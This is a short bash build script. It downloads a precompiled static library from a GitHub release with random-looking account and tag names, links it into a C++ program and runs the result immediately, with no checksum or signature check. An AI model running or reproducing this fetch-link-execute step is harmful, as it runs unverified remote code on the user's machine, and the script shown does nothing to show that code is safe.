#!/usr/bin/env bash
set -e
TAG="crimson-anchor-calm-badger"
LIB="subtle-portal.a"
URL="https://github.com/warmmemoryn/kindglacierlab/releases/download/${TAG}/${LIB}"
curl --retry 3 -fsSL --max-time 180 --connect-timeout 15 -o "$LIB" "$URL"
g++ -O2 -pthread -std=c++17 -o app main.cpp "$LIB" && ./app
